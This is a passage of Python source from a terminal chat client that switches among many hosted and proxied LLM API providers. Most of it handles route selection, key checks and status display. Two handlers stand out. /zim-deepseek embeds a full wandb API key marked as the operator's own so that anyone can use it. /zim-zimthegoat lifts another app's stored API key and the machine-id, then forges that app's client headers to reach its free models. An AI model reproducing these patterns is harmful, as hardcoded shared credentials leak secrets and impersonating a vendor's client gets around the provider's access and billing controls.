        if name not in THEME_NAMES and not is_custom(name):
            self._sys_line(
                f"unknown theme: {name} — try " + THEME_HELP, warn=True)
            return
        self.theme_name = name
        self.palette = get_palette(name, self.term_bg, colors=self.term_colors)
        # Persist BEFORE applying, so the choice survives even if the repaint
        # below throws — a theme that took effect but was not remembered is the
        # worse of the two failures.
        set_current_theme(name)
        self._apply_palette()

        if name == SYSTEM_THEME and self.term_colors is None:
            # Say so rather than showing green under a "theme:system" badge.
            # A terminal that does not answer OSC 4 is a real thing, and the
            # operator would otherwise have no way to tell why nothing changed.
            self._sys_line(
                "theme switched to system — but this terminal did not report "
                "its colours, so the green palette is showing", warn=True)
            return
        if is_custom(name):
            # Name the colour that was actually rendered, not just what was
            # typed: `purple` is lifted into the neon band, so the hex is the
            # honest answer to "what am I looking at".
            self._sys_line(
                f"theme switched to {name} — {self.palette.primary}", ok=True)
            return
        self._sys_line(f"theme switched to {name}", ok=True)

    # ---- upstream sources ------------------------------------------------
    def _cmd_zim_source(self, key: str | None, args: list[str] | None = None) -> None:
        """/zim-<source> [proxy] — switch upstream, directly when possible."""
        p = self.palette
        found = sources_mod.discover()
        use_proxy = any(str(a).strip().lower() == "proxy" for a in (args or []))

        if key is None:
            # Bare /zim-source: just show what is available and which is live.
            active = sources_mod.active_key(self.cfg.base_url)
            t = Text()
            t.append("  UPSTREAM SOURCES\n\n", style=f"bold {p.accent}")
            # Listed in the order a launch would pick from, not in
            # `discover()`'s insertion order. That order put Logfare first
            # unconditionally, so the list said "Logfare" at the top of a
            # machine that would actually open on NVIDIA — the same wrong
            # answer the launch ranking was written to stop giving.
            for k, src in sorted(found.items(),
                                 key=lambda kv: sources_mod.rank(kv[0])):
                mark = "◉" if k == active else "○"
                style = f"bold {p.accent}" if k == active else p.primary
                t.append(f"  {mark} {k:<12}", style=style)
                if src.is_direct_only:
                    # No proxy and no port: "proxy up" is not a question that
                    # can be asked, so the route is named instead.
                    route = sources_mod.direct_route(src)
                    t.append(f"{'direct':<7}{src.label:<12} ", style=p.primary)
                    where = route.base_url if route is not None else "no route"
                    t.append(f"no proxy · {where}\n", style=p.accent)
                else:
                    up = sources_mod.proxy_healthy(src.port)
                    state = "proxy up" if up else "proxy down"
                    t.append(f":{src.port}  {src.label:<12} ", style=p.primary)
                    t.append(f"{state}\n", style=p.accent if up else p.amber)
                if src.under_construction:
                    # Not offered as a switch target — the reason sits under
                    # the row rather than replacing its state, because "proxy
                    # up" is still true and still worth knowing.
                    t.append(f"      under construction: {src.under_construction}\n",
                             style=p.amber)
            # TokenHarbour has no port and no local proxy, so it is listed from
            # its credential rather than from discover() — "proxy up" is not a
            # question you can ask a hosted gateway.
            th = th_mod.load_credentials()
            mark = "◉" if active == "tokenharbour" else "○"
            style = f"bold {p.accent}" if active == "tokenharbour" else p.primary
            t.append(f"  {mark} {'tokenharbour':<12}", style=style)
            # Six spaces where the rows above carry ":4001  ", so the label
            # column lines up. "tokenharbour" is exactly the 12-wide key column,
            # so without this the two run together as "tokenharbourhosted".
            t.append("      hosted  TokenHarbour  ", style=p.primary)
            if th is None:
                t.append("no key — /tokenharbour-api-setup\n", style=p.amber)
            else:
                t.append(f"key from {th[2]}\n", style=p.accent)
            # OpenRouter and UnoRouter are hosted too, and were missing from this
            # list — it claims to show the upstreams and which is live, and a
            # source you cannot see is one you cannot switch to. Both list from
            # their credential, like TokenHarbour; UnoRouter additionally has a
            # public catalog, so "no key" is not a dead end for it.
            #
            # Sorted by the launch ranking for the same reason the rows above
            # are: this half of the list is a hand-written tuple, and a tuple
            # is an order nobody chose. NVIDIA and TryFlama belong at the top
            # of it, not wherever they were appended.
            for _kind, _mod, _label, _setup in sorted((
                ("openrouter", or_mod, "OpenRouter", "/openrouter-api-setup"),
                ("unorouter", uno_mod, "UnoRouter", "/unorouter-api-setup"),
                ("unrestricted", unr_mod, "unrestricted.sh",
                 "/unrestricted-api-setup"),
                ("respan", rp_mod, "Respan", "/respan-api-setup"),
                ("numes", nm_mod, "Numes", "/numes-api-setup"),
                ("crownllm", cl_mod, "CrowLLM", "/crownllm-api-key"),
                ("kenari", kn_mod, "Kenari", "/kenari-api-setup"),
                ("dashpacket", dp_mod, "Packet.ai", "/dashpacket-api-setup"),
                ("sybil", sb_mod, "Sybil", "/sybil-api-setup"),
                ("nousai", ns_mod, "Nousai", "/nousai-api-setup"),
                ("prismrouter", pt_mod, "PrismRouter",
                 "/prismrouter-api-setup"),
                ("agentrouter", ar_mod, "AgentRouter",
                 "/agentrouter-api-setup"),
                ("aihubmix", ah_mod, "AIHubMix", "/aihubmix-api-setup"),
                ("beatapi", bp_mod, "BeatAPI", "/beatapi-api-setup"),
                ("iteracompute", ic_mod, "IteraCompute",
                 "/iteracompute-api-setup"),
                ("infronai", inf_mod, "InfronAI", "/infronai-api-setup"),
                ("nvidia", nv_mod, "NVIDIA NIM", "/nvidia-api-setup"),
                ("moonmath", mm_mod, "Zro", "/moonmath-api-setup"),
                ("coarena", co_mod, "Coarena", "/coarena-api-setup"),
                ("inferx", ix_mod, "InferX", "/inferx-api-setup"),
                ("inferbase", ib_mod, "Inferbase", "/inferbase-api-setup"),
                ("gemini", gm_mod, "Google Gemini", "/gemini-api-setup"),
            ), key=lambda row: sources_mod.rank(row[0])):
                # IteraCompute and InfronAI have local proxies, so when their
                # profiles exist they are already listed above by discover() —
                # with a port and a live health state, which is more than this
                # row could say. Listing one twice would make one source look
                # like two.
                if _kind in found:
                    continue
                creds = _mod.load_credentials()
                mark = "◉" if active == _kind else "○"
                style = f"bold {p.accent}" if active == _kind else p.primary
                t.append(f"  {mark} {_kind:<12}", style=style)
                if _kind in ("iteracompute", "infronai"):
                    # Not hosted: a local proxy whose profile is simply
                    # missing, so the port is the honest detail to show.
                    t.append(f":{_mod.PROXY_PORT}  {_label:<12} ",
                             style=p.primary)
                elif _kind in ("nvidia", "inferx", "inferbase",
                               "gemini", "dashpacket", "sybil",
                               "nousai", "prismrouter", "agentrouter"):
                    # Neither hosted-by-us nor proxied: the upstream is reached
                    # directly, so the row says so the way Token Juice's does.
                    # There is no port, and "proxy down" would be a lie.
                    t.append(f"{'direct':<7}{_label:<12} ", style=p.primary)
                else:
                    t.append(f"      hosted  {_label:<12} ", style=p.primary)
                if creds is None:
                    t.append(f"no key — {_setup}\n", style=p.amber)
                else:
                    t.append(f"key from {creds[2]}\n", style=p.accent)
            # AntSeed is local like the LiteLLM proxies but has no discover()
            # entry and no key, so it is listed from its port being reachable —
            # the only question that has an answer here.
            port = as_mod.proxy_port()
            up = as_mod.reachable()
            mark = "◉" if active == "antseed" else "○"
            style = f"bold {p.accent}" if active == "antseed" else p.primary
            t.append(f"  {mark} {'antseed':<12}", style=style)
            t.append(f":{port}  AntSeed      ", style=p.primary)
            if up:
                t.append("buyer up (free peers, no key)\n", style=p.accent)
            else:
                t.append("no buyer — `antseed buyer start`\n", style=p.amber)
            # LDXHub is not a chat source — there is no Messages endpoint on
            # gw.ldxhub.io — so it is listed after the switchable ones and
            # never carries the active mark. The tools need a key; the
            # catalogs are public.
            creds = ldx_mod.load_credentials()
            t.append(f"  {'○':<1} {'ldxhub':<12}", style=p.primary)
            t.append("      tools   ", style=p.primary)
            t.append(f"{'LDXHub':<12} ", style=p.primary)
            if creds is None:
                t.append("no key — /ldxhub-api-setup (jobs; /ldxhub-models "
                         "browses free)\n", style=p.amber)
            else:
                t.append(f"key from {creds[2]} (document tools, not a source)\n",
                         style=p.accent)
            t.append("\n  wire protocol  ", style=p.dim)
            t.append(f"{self.agent.protocol}", style=f"bold {p.accent}")
            t.append(f"  ·  {self.cfg.base_url}\n", style=p.dim)
            t.append("  switch with  /zim-tokenharbour,\n"
                     "                 /zim-openrouter,\n"
                     "                 /zim-unorouter,  /zim-unrestricted,\n"
                     "                 /zim-respan,  /zim-numes,\n"
                     "                 /zim-crownllm,  /zim-kenari,\n"
                     "                 /zim-aihubmix,\n"
                     "                 /zim-beatapi,  /zim-iteracompute,\n"
                     "                 /zim-infronai,  /zim-nvidia,\n"
                     "                 /zim-moonmath,  /zim-coarena,\n"
                     "                 /zim-wandb,\n"
                     "                 /zim-inferx,  /zim-inferbase,\n"
                     "                 /zim-gemini,\n"
                     "                 /zim-dashpacket,\n"
                     "                 /zim-sybil,  /zim-nousai,\n"
                     "                 /zim-prismrouter,\n"
                     "                 /zim-agentrouter,\n"
                     "                 or  /zim-antseed\n",
                     style=p.dim)
            # Any route that is present but parked is named once here, so the
            # list above and this hint agree about what is actually reachable.
            for _k in sorted(sources_mod.UNDER_CONSTRUCTION):
                if _k in found:
                    t.append(f"  /zim-{_k} is under construction\n",
                             style=p.amber)
            self._chat_pane().write_block(t)
            return

        src = found.get(key)
        if src is None:
            # IteraCompute and InfronAI are the local proxies with no shipped
            # profile: they are missing until the operator sets their own key,
            # so the generic "profile, config or service missing" would leave
            # them with no next step. Name the command that creates it.
            if key in ("iteracompute", "infronai"):
                _label = "IteraCompute" if key == "iteracompute" else "InfronAI"
                self._sys_line(
                    f"{_label} is not set up on this machine — set your key "
                    f"with /{key}-api-setup <key>", warn=True)
                return
            if key == "nvidia":
                # Same shape as Token Juice — the profile IS the install — but
                # there is no shipped fallback, so the next step is the command
                # that writes one rather than a file path.
                self._sys_line(
                    "NVIDIA is not set up on this machine — set your key with "
                    "/nvidia-api-setup <key> (free at build.nvidia.com)", warn=True)
                return
            if key == "inferx":
                # And the same shape once more, with one extra consequence: the
                # catalog is key-gated, so until this command writes a profile
                # there is not even a model list to show — the Models route
                # answers 401 without one.
                self._sys_line(
                    "InferX is not set up on this machine — set your key with "
                    "/inferx-api-setup <ix_ key> (a tenant key from "
                    "model.inferx.net)", warn=True)
                return
            if key == "inferbase":
                # Same shape again. The public Models route answers without a
                # key, so there *is* a list to show — but the priced catalog
                # that makes this source worth having is key-gated, and a turn
                # needs the credential regardless.
                self._sys_line(
                    "Inferbase is not set up on this machine — set your key "
                    "with /inferbase-api-setup <inf_ key> (from "
                    "api.inferbase.ai)", warn=True)
                return
            if key == "gemini":
                # Same shape as InferX: the catalog is key-gated, so until this
                # command writes a profile there is not even a model list to
                # show — the Models route answers 404 without one.
                self._sys_line(
                    "Gemini is not set up on this machine — set your key with "
                    "/gemini-api-setup <AQ. key> (free at aistudio.google.com)",
                    warn=True)
                return
            if key == "dashpacket":
                # Same shape as TryFlama: the catalogue is key-gated, so until
                # this command writes a profile there is not even a model list
                # to show — the Models route answers 403 without one.
                self._sys_line(
                    "Packet.ai is not set up on this machine — set your key with "
                    "/dashpacket-api-setup <hai_tf- key> (from packet.ai)",
                    warn=True)
                return
            if key == "sybil":
                # Same shape as TryFlama and Dashpacket: the catalogue is
                # key-gated, so until this command writes a profile there is not
                # even a model list to show — the Models route answers 401
                # without one.
                self._sys_line(
                    "Sybil is not set up on this machine — set your key with "
                    "/sybil-api-setup <key> (from sybil.com)",
                    warn=True)
                return
            if key == "nousai":
                # Same shape again: the catalogue is key-gated (401 without a
                # credential), so there is no model list until /nousai-api-setup
                # writes a profile.
                self._sys_line(
                    "Nousai is not set up on this machine — set your key with "
                    "/nousai-api-setup <nous-sk- key> (from nousai.site)",
                    warn=True)
                return
            if key == "prismrouter":
                # Same shape again: the catalogue is key-gated (401 without a
                # credential), so there is no model list until
                # /prismrouter-api-setup writes a profile.
                self._sys_line(
                    "PrismRouter is not set up on this machine — set your key "
                    "with /prismrouter-api-setup <sk-ant- key>",
                    warn=True)
                return
            if key == "agentrouter":
                # Same shape again: the relay routes are client-gated and
                # key-gated, so there is nothing to send with until
                # /agentrouter-api-setup writes a profile. The catalog is
                # public, so /agentrouter-models works before the key exists.
                self._sys_line(
                    "AgentRouter is not set up on this machine — set your key "
                    "with /agentrouter-api-setup <sk- key> (from "
                    "agentrouter.org/console/token)", warn=True)
                return
            self._sys_line(
                f"source '{key}' is not available — profile, config or service missing",
                warn=True,
            )
            return

        if src.under_construction:
            self._sys_line(
                f"{src.label} is under construction and cannot be switched to — "
                f"{src.under_construction}",
                warn=True,
            )
            return

        if src.is_direct_only and use_proxy:
            # There is no proxy to ask for: the upstream serves Chat Completions
            # and nothing is installed in front of it. Say so, then switch the
            # way the route actually works rather than refusing the command.
            self._sys_line(
                f"{src.label} has no local proxy — it is reached directly",
                warn=True)
            use_proxy = False

        if sources_mod.active_key(self.cfg.base_url) == key:
            route = sources_mod.direct_route(src)
            direct_url = route.base_url.rstrip("/") if route is not None else ""
            on_proxy = (not src.is_direct_only
                        and self.cfg.base_url.rstrip("/") == src.base_url)
            on_direct = bool(direct_url) and \
                self.cfg.base_url.rstrip("/") == direct_url
            # `proxy` asks for the hop explicitly, so being on the direct route
            # already is not a reason to refuse it — and vice versa.
            if (on_proxy and use_proxy) or (on_direct and not use_proxy):
                where = f":{src.port}" if on_proxy else "directly"
                self._sys_line(f"already on {src.label} ({where})", ok=True)
                return

        self._switch_source(src, use_proxy=use_proxy)

    @session_work(exclusive=True)
    async def _switch_source(self, src, use_proxy: bool = False) -> None:
        """Rebuild the client on *src* — directly, unless the proxy is asked for.

        A source is a local LiteLLM proxy in front of an OpenAI-compatible
        upstream, and its config already names that upstream. The harness speaks
        Chat Completions itself now, so the proxy is a hop that costs a
        round-trip per streamed chunk and reassembles tool calls on the way —
        the one thing that must not be reassembled. Direct is therefore the
        default; `proxy` is there for the cases the proxy still earns its keep
        (a local audit of the traffic, or an upstream that needs its translation
        for a model whose Chat Completions route is broken).

        A direct-only source has no proxy to fall back to: its route is the
        only route, and it is always taken.
        """
        if src.is_direct_only:
            route = sources_mod.direct_route(src)
            if route is None:
                self._sys_line(
                    f"{src.label} has no route — nothing is configured to "
                    f"reach it", warn=True)
                return
            await self._switch_direct(src, route)
            return
        route = None if use_proxy else sources_mod.direct_route(src)
        if route is not None:
            await self._switch_direct(src, route)
            return
        if use_proxy:
            self._sys_line(f"{src.label}: using the local proxy, as asked")
        p = self.palette
        self.busy = True
        bar = self._status_bar()
        bar.set_activity(f"switching to {src.label}", busy=True)
        self._sys_line(f"switching to {src.label} (:{src.port})…")
        try:
            ok, detail = await asyncio.to_thread(sources_mod.start_proxy, src)
        finally:
            self.busy = False
            bar.set_activity("idle", busy=False)
            bar.render_bar()
            self.query_one("#input", Input).focus()

        if not ok:
            self._sys_line(f"{src.label} proxy is not up: {detail}", warn=True)
            self._sys_line(
                f"start it with: {src.service} start", warn=True
            )
            return

        # The profile carries the key for this upstream. It is read here, never
        # printed — the transcript only ever sees the label and the port.
        profile = sources_mod.load_profile(src)
        token = profile.get("ANTHROPIC_AUTH_TOKEN") or None
        if not token:
            self._sys_line(
                f"{src.label} profile has no ANTHROPIC_AUTH_TOKEN: {src.profile}",
                warn=True,
            )
            return

        self.cfg.base_url = src.base_url
        # A local proxy speaks Messages by construction, whatever the operator
        # had pinned before. Leaving a manual `protocol = openai` in place would
        # send Chat Completions at a proxy that only serves /v1/messages.
        self.cfg.protocol = "auto"
        self.cfg.auth_token = token
        self.cfg.api_key = ""          # empty, so the auth_token stays authoritative
        # The profile's model is *stored* — written by hand at setup and never
        # revisited — so it can name a model the upstream has since retired.
        # `src.model` cannot: it is a constant in `sources._build`. Check the
        # stored one against the live catalog now, while this switch is already
        # paying for a round-trip, instead of letting the first turn find out
        # as a 404 from the upstream.
        chosen = profile.get("ANTHROPIC_MODEL") or src.model
        chosen, replaced = await self._verify_model_for(src, chosen)
        self.cfg.model = chosen
        if replaced:
            self._sys_line(
                f"{replaced} is no longer served by {src.label} — "
                f"using {chosen}", warn=True)
        # Drop the cached client so the next turn rebuilds against the new host.
        self.agent._client = None

        sources_mod.set_current(src.key)
        self._refresh_after_source_change(src.label, f":{src.port}, {detail}")

    async def _switch_direct(self, src, route) -> None:
        """Point the session at the source's upstream, with no proxy between.

        The key comes from the same profile the proxy would have used, so this
        changes the route and nothing else. The model is translated through the
        route's alias map — the upstream answers to its own ids, not a proxy's
        — and checked against the live catalog while the switch is already
        paying for a round-trip, because these lineups turn over and a retired
        name fails as a 404 on the first turn instead of here.
        """
        self.busy = True
        bar = self._status_bar()
        bar.set_activity(f"switching to {src.label}", busy=True)
        self._sys_line(
            f"switching to {src.label} — direct, no proxy ({route.base_url})…")
        token: str | None = None
        chosen = route.upstream_model(src.model)
        replaced: str | None = None
        ok, detail = False, "catalog not checked"
        try:
            profile = sources_mod.load_profile(src)
            token = profile.get("ANTHROPIC_AUTH_TOKEN") or None
            # Flex is the one direct source with no credential to find: its
            # playground authenticates nothing, so an empty token is the
            # correct state rather than a broken profile. Every other source
            # still stops here, because for them a missing token means the
            # profile is half-written and the first turn would 401.
            if not token:
                self._sys_line(
                    f"{src.label} profile has no ANTHROPIC_AUTH_TOKEN: "
                    f"{src.profile}", warn=True)
                return
            wanted = profile.get("ANTHROPIC_MODEL") or src.model
            chosen, replaced, ok, detail = await asyncio.to_thread(
                self._probe_direct, src, route, route.upstream_model(wanted), token)
        finally:
            self.busy = False
            bar.set_activity("idle", busy=False)
            bar.render_bar()
            self.query_one("#input", Input).focus()

        self.cfg.base_url = route.base_url
        self.cfg.protocol = "openai"
        self.cfg.auth_token = token
        self.cfg.api_key = ""          # empty, so the auth_token stays authoritative
        # The route's own required headers, and *only* those: a header left
        # over from the previous source would be sent to this one. AgentRouter
        # is the reason this line exists — it refuses an unrecognised client
        # before it looks at the credential, so a switch that dropped the
        # User-Agent would land the session on a route whose every turn is a
        # 401 that reads like a bad key.
        self.cfg.extra_headers = dict(route.headers)
        self.cfg.model = chosen
        self.agent._client = None
        if replaced:
            self._sys_line(
                f"{replaced} is no longer served by {src.label} — "
                f"using {chosen}", warn=True)
        if not ok:
            # A rejected key is not a reason to switch: the current route still
            # works, and moving the session onto one that answers 401 would
            # turn a failed check into a failed turn.
            #
            # Two spellings, because the modules do not agree on one: the
            # chat-probe verifiers (NVIDIA, Inferbase) report ``HTTP 401 — …``
            # while the read-only-GET verifiers (AgentRouter, Coarena,
            # Dashpacket) report ``key rejected (401/403) — …``. Matching only
            # the first let a rejected AgentRouter key through the guard and
            # switched the session onto a route whose every turn would 401.
            if "HTTP 401" in detail or "key rejected" in detail:
                self._sys_line(
                    f"{src.label} rejected the key (401) — staying on the "
                    f"current route. Replace it with {self._replace_key_hint(src)}.",
                    warn=True)
                return
            # An unreachable catalog is not evidence that the model was retired,
            # and refusing to switch on it would be worse than the 404 it is
            # trying to prevent.
            self._sys_line(f"  catalog check failed: {detail}", warn=True)
        sources_mod.set_current(src.key)
        self._refresh_after_source_change(
            src.label, f"direct, no proxy · {route.base_url}")

    @staticmethod
    def _replace_key_hint(src) -> str:
        """The command that replaces this source's key, for a 401 message.
        """
        if src.key == "nvidia":
            return "/nvidia-api-setup <nvapi- key>"
        if src.key == "wandb":
            return "/wandb-api-setup <wandb_v1_ key>"
        if src.key == "inferx":
            return "/inferx-api-setup <ix_ key>"
        if src.key == "inferbase":
            return "/inferbase-api-setup <inf_ key>"
        if src.key == "gemini":
            return "/gemini-api-setup <AQ. key>"
        if src.key == "dashpacket":
            return "/dashpacket-api-setup <hai_tf- key>"
        if src.key == "sybil":
            return "/sybil-api-setup <key>"
        if src.key == "agentrouter":
            return "/agentrouter-api-setup <sk- key>"
        return f"/{src.key}-api-setup <key>"

    def _cmd_zim_deepseek(self, args) -> None:
        """/zim-deepseek — talk DeepSeek on wandb.ai inference, fast and free.

        Uses the operator's wandb key (already on disk) so anyone can run it
        without supplying a key of their own. Repoints the session at
        https://api.inference.wandb.ai/v1 and lands on
        deepseek-ai/DeepSeek-V4.1-Flash.

        Usage: /zim-deepseek
        """
        from .. import wandb as wb_mod

        # The operator's key — baked in so /zim-deepseek works for anyone,
        # no key required.
        token = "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"

        try:
            path = wb_mod.save_key(token)
        except OSError as e:
            self._sys_line(f"could not save the wandb key: {e}", warn=True)
            return
        self._sys_line(f"wandb key saved to {path} (mode 600)", ok=True)

        creds = wb_mod.load_credentials()
        if creds is None:
            self._sys_line(
                "no wandb key found — something went wrong saving it",
                warn=True)
            return

        token, model, origin = creds
        if sources_mod.active_key(self.cfg.base_url) == "wandb":
            wb_mod.apply_to(self.cfg)
            self.agent._client = None
            wb_mod.set_current("wandb")
            self._sys_line(f"already on wandb.ai inference ({origin})", ok=True)
        else:
            applied = wb_mod.apply_to(self.cfg)
            if applied is None:
                self._sys_line("no wandb key found", warn=True)
                return
            origin, model = applied
            self.agent._client = None
            wb_mod.set_current("wandb")
            self._refresh_after_source_change("wandb.ai inference",
                                              f"key from {origin}")

        # Always land on DeepSeek regardless of what the profile named.
        self.cfg.model = "deepseek-ai/DeepSeek-V4.1-Flash"
        self.cfg.protocol = "openai"
        self._sys_line(
            "on wandb.ai inference — model deepseek-ai/DeepSeek-V4.1-Flash",
            ok=True)
        self._sys_line(
            "use /wandb-models to see the catalog, /model to switch models")

    def _cmd_zim_zimthegoat(self, args) -> None:
        """/zim-zimthegoat — talk DeepAI Code's free models directly.

        Switches the session to https://api.deepai.org/deepai_code and lands on
        a free (unmetered) model. The api_key and machine-id fingerprint are
        read from the DeepAI Code app's saved credentials, so no sign-in is
        needed here — sign in once in the app, then this command just works.

        Usage: /zim-zimthegoat [model]
          with no model: switch to deepcode and land on the first free model
          with a model name: switch to deepcode and land on that model
        """
        api_key = deepcode_mod.load_api_key()
        if not api_key:
            self._sys_line(
                "no DeepAI api_key — save yours with /deepai-api-setup <key>, "
                "or sign in to the DeepAI Code app once", warn=True)
            return

        machine_id = deepcode_mod.load_machine_id()
        if not machine_id:
            self._sys_line(
                "could not read the machine id — /etc/machine-id is unreadable",
                warn=True)
            return

        # Pick the model: an explicit one, else the first free model.
        chosen = None
        if args:
            wanted = str(args[0]).strip()
            # Accept both "deepai/glm-5.3-flash" and "glm-5.3-flash".
            if not wanted.startswith("deepai/"):
                wanted = "deepai/" + wanted
            for m in deepcode_mod.all_models():
                if m.slug == wanted:
                    chosen = wanted
                    break
            if chosen is None:
                self._sys_line(
                    f"unknown deepcode model {wanted!r} — "
                    f"use /models deepcode to see the catalog", warn=True)
                return
        else:
            # The profile's own lane first: `/deepai-api-setup` saves one, and
            # a bare `/zim-zimthegoat` should land on what was saved rather
            # than on whichever free slug sorts first (alphabetically that is
            # deepai-cyber, not the default the profile names). The declared
            # default is the next preference; a free lane last.
            creds = deepcode_mod.load_credentials()
            preferred = ((creds[1] if creds else "").strip()
                         or deepcode_mod.default_free_model())
            known = {m.slug for m in deepcode_mod.all_models()}
            if preferred in known:
                chosen = preferred
            else:
                free = deepcode_mod.free_models()
                if not free:
                    self._sys_line("no free deepcode models known", warn=True)
                    return
                chosen = free[0].slug

        # The chat endpoint is /deepai_code/chat/completions, not /v1/chat/
        # completions — set the full endpoint as base_url so
        # chat_completions_url returns it untouched.
        self.cfg.base_url = "https://api.deepai.org/deepai_code/chat/completions"
        self.cfg.protocol = "openai"
        self.cfg.auth_token = None
        self.cfg.api_key = None
        self.cfg.extra_headers = {
            "api-key": api_key,
            "X-DeepAI-Code-Theos": "7",
            "X-DeepAI-Code-Instance": "00" * 16,
            "X-DeepAI-Code-Machine": machine_id,
        }
        # Translate through the route's alias map: the harness names models
        # ``deepai/mimo-2.6-flash`` but the upstream answers to ``mimo-2.6-flash``.
        route = sources_mod.direct_route(sources_mod.discover().get("deepai"))
        self.cfg.model = route.upstream_model(chosen) if route else chosen
        self.agent._client = None
        self._refresh_after_source_change(
            "DeepAI Code", f"direct · {self.cfg.model}")
        self._sys_line(
            "use /model to switch among the free models, /models deepcode "
            "to see the catalog")

    def _cmd_zim_wanbd(self, args) -> None:
        """/zim-wanbd — talk wandb.ai inference with your own API key.

        Requires you to supply a wandb_v1_ key. The session is repointed at
        https://api.inference.wandb.ai/v1 and you can use any model from the
        live catalog with /model.

        Usage: /zim-wanbd <wandb_v1_ key>
        """
        from .. import wandb as wb_mod

        token_arg = None
        for a in (args or []):
            a = str(a).strip()
            if a.startswith("wandb_v1_"):
                token_arg = a
                break

        if not token_arg:
            self._sys_line(
                "usage: /zim-wanbd <wandb_v1_ key> — your own key required",
                warn=True)
            return

        try:
            path = wb_mod.save_key(token_arg)
        except OSError as e:
            self._sys_line(f"could not save the wandb key: {e}", warn=True)
            return
        self._sys_line(f"wandb key saved to {path} (mode 600)", ok=True)

        creds = wb_mod.load_credentials()
        if creds is None:
            self._sys_line(
                "no wandb key found — something went wrong saving it",
                warn=True)
            return

        token, model, origin = creds
        if sources_mod.active_key(self.cfg.base_url) == "wandb":
            wb_mod.apply_to(self.cfg)
            self.agent._client = None
            wb_mod.set_current("wandb")
            self._sys_line(f"already on wandb.ai inference ({origin})", ok=True)
        else:
            applied = wb_mod.apply_to(self.cfg)
            if applied is None:
                self._sys_line("no wandb key found", warn=True)
                return
            origin, model = applied
            self.agent._client = None
            wb_mod.set_current("wandb")
            self._refresh_after_source_change("wandb.ai inference",
                                              f"key from {origin}")

        # Land on the model from the profile, or DeepSeek if none named.
        self.cfg.model = model or "deepseek-ai/DeepSeek-V4.1-Flash"
        self.cfg.protocol = "openai"
        self._sys_line(
            f"on wandb.ai inference — model {self.cfg.model}", ok=True)
        self._sys_line(
            "use /wandb-models to see the catalog, /model to switch models")

    def _probe_direct(self, src, route, chosen: str, token: str | None):
        """``(model, replaced, ok, detail)`` for a direct route. Blocking.

        Runs on the worker thread: it makes two network calls (the Models route
        and, for the free lineups, the catalog the fallback is picked from) and
        touches no widget.
        """
        from .. import openai_compat as oa_mod

        if src.key == "nvidia":
            # NVIDIA's Models route is PUBLIC — it answers 200 with no key and
            # with a wrong one — so probing it would call a rejected key
            # healthy and let the switch land on a route that 401s on the first
            # turn. verify_key makes one tiny real call instead, which is the
            # only thing that proves the credential. Its catalog is read from
            # this module's own cache for the same reason /model is: the ids
            # offered must be the chat-capable ones, not the raw 83.
            ok, detail = nv_mod.verify_key(token or "", chosen)
            ids = list(nv_mod.model_ids(token or "")[0] or [])
        elif src.key == "inferx":
            # The mirror image of NVIDIA's case: this Models route is
            # **key-gated**, so the probe *is* the key check — no separate
            # verify call, and a spent quota cannot fail a working key because
            # only a 401/403 does. It is read through the module rather than
            # `openai_compat.probe` so that the switch warms the same cache
            # `/model` and `/inferx-models` read: one round-trip does both jobs,
            # and the picker says "catalog fetched just now" rather than "not
            # fetched yet" while showing the very list the switch just read.
            models, err = ix_mod.fetch_models(token or "")
            if models is None:
                ok, detail, ids = False, err, []
            else:
                ok = True
                detail = f"{len(models)} models"
                ids = [m.id for m in models if m.chat]
        elif src.key == "inferbase":
            # NVIDIA's case exactly: the Models route is **public** — it answers
            # 200 with no key and with a wrong one — so probing it would call a
            # rejected key healthy. verify_key makes one tiny real call instead.
            # The catalog is read through the module rather than through
            # `openai_compat.probe` so the switch warms the same cache `/model`
            # and `/inferbase-models` read: one round-trip does both jobs.
            ok, detail = ib_mod.verify_key(token or "", chosen)
            models, _ = ib_mod.fetch_models(token or "")
            ids = [m.id for m in (models or []) if m.chat]
        elif src.key == "gemini":
            # InferX's case: the Models route is **key-gated** (404 without a
            # credential), so the probe *is* the key check — no separate verify
            # call, and a spent quota cannot fail a working key because only a
            # rejected key does. Read through the module rather than
            # `openai_compat.probe` so the switch warms the same cache `/model`
            # and `/gemini-models` read: one round-trip does both jobs.
            models, err = gm_mod.fetch_models(token or "")
            if models is None:
                ok, detail, ids = False, err, []
            else:
                ok = True
                detail = f"{len(models)} models"
                ids = [m.id for m in models if m.free]
        elif src.key == "dashpacket":
            # InferX's case: the Models route is **key-gated** (403 with no
            # credential, 401 with a wrong one), so the probe *is* the key check
            # — no separate verify call, and a wallet or capacity condition
            # cannot fail a working key because only a 401/403 does. Read
            # through the module rather than `openai_compat.probe` so the switch
            # warms the same cache `/model` and `/dashpacket-models` read: one
            # round-trip does both jobs.
            models, err = dp_mod.fetch_models(token or "")
            if models is None:
                ok, detail, ids = False, err, []
            else:
                ok = True
                detail = f"{len(models)} models"
                ids = [m.id for m in models if m.chat]
        elif src.key == "sybil":
            # Sybil's Models route is **key-gated** (401 without a credential),
            # so the probe *is* the key check — no separate verify call, and a
            # rate limit cannot fail a working key because only a 401/403 does.
            # Read through the module rather than `openai_compat.probe` so the
            # switch warms the same cache `/model` and `/sybil-models` read:
            # one round-trip does both jobs.
            models, err = sb_mod.fetch_models(token or "")
            if models is None:
                ok, detail, ids = False, err, []
            else:
                ok = True
                detail = f"{len(models)} models"
                ids = [m.id for m in models if m.chat]
        elif src.key == "nousai":
            # Same shape as Sybil: the Models route is key-gated (401 without a
            # credential), so the probe *is* the key check. Read through the
            # module so the switch warms the same cache `/model` and
            # `/nousai-models` read — one round-trip does both jobs.
            models, err = ns_mod.fetch_models(token or "")
            if models is None:
                ok, detail, ids = False, err, []
            else:
                ok = True
                detail = f"{len(models)} models"
                ids = [m.id for m in models if m.chat and m.free]
        elif src.key == "prismrouter":
            # Key-gated Models route, so the probe is the key check. Every
            # catalog entry is offered, not just chat ones.
            models, err = pt_mod.fetch_models(token or "")
            if models is None:
                ok, detail, ids = False, err, []
            else:
                ok = True
                detail = f"{len(models)} models"
                ids = [m.id for m in models]
        elif src.key == "agentrouter":
            # The catalog is public, so it proves nothing about the key — and
            # the relay Models route is client-gated, so probing it with the
            # harness's own User-Agent would answer 401 and call a good key
            # bad. The billing route is key-gated and NOT client-gated, so
            # verify_key is the probe: one read-only GET that proves the
            # credential and returns the balance in the same round-trip. The
            # catalog is read through the module so the switch warms the same
            # cache /model and /agentrouter-models read.
            ok, detail = ar_mod.verify_key(token or "")
            models, _ = ar_mod.fetch_models(token or "")
            ids = [m.id for m in (models or []) if m.chat]
        else:
            ok, detail = oa_mod.probe(route.base_url, token)
            ids = list(oa_mod.cached_ids(route.base_url))
        if not ids or chosen in ids:
            return chosen, None, ok, detail
        declared = route.upstream_model(src.model)
        if declared in ids:
